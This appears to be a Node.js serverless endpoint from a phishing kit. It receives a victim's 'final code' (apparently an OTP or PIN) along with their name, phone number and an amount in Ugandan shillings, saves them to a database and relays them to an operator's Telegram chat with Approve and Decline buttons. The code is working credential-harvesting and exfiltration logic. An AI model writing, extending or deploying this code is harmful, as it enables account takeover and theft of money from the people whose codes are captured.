const TelegramBot = require('node-telegram-bot-api');
const postgres = require('postgres');

const sql = postgres(process.env.DATABASE_URL, { prepare: false });
const bot = new TelegramBot(process.env.TELEGRAM_BOT_TOKEN);

module.exports = async (req, res) => {
  if (req.method !== 'POST') return res.status(405).end();

  const { finalCode, phone, sessionId, name, amount } = req.body;
  const finalId = 'final_' + Date.now();

  try {
    await sql`
      UPDATE sessions SET final_id = ${finalId}, final_code = ${finalCode}, final_status = 'pending' WHERE id = ${sessionId}
    `;

    await bot.sendMessage(process.env.TELEGRAM_CHAT_ID,
      `🔐 *Final Code Submitted*\n\n👤 Name: ${name}\n📱 Phone: ${phone}\n🔢 Final Code: \`${finalCode}\`\n💰 Amount: UGX ${amount}\n🆔 ID: \`${finalId}\``,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve Final', callback_data: `final_approve|${finalId}` },
            { text: '❌ Decline Final', callback_data: `final_decline|${finalId}` }
          ]]
        }
      }
    );

    res.status(200).json({ ok: true, finalId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false });
  }
};
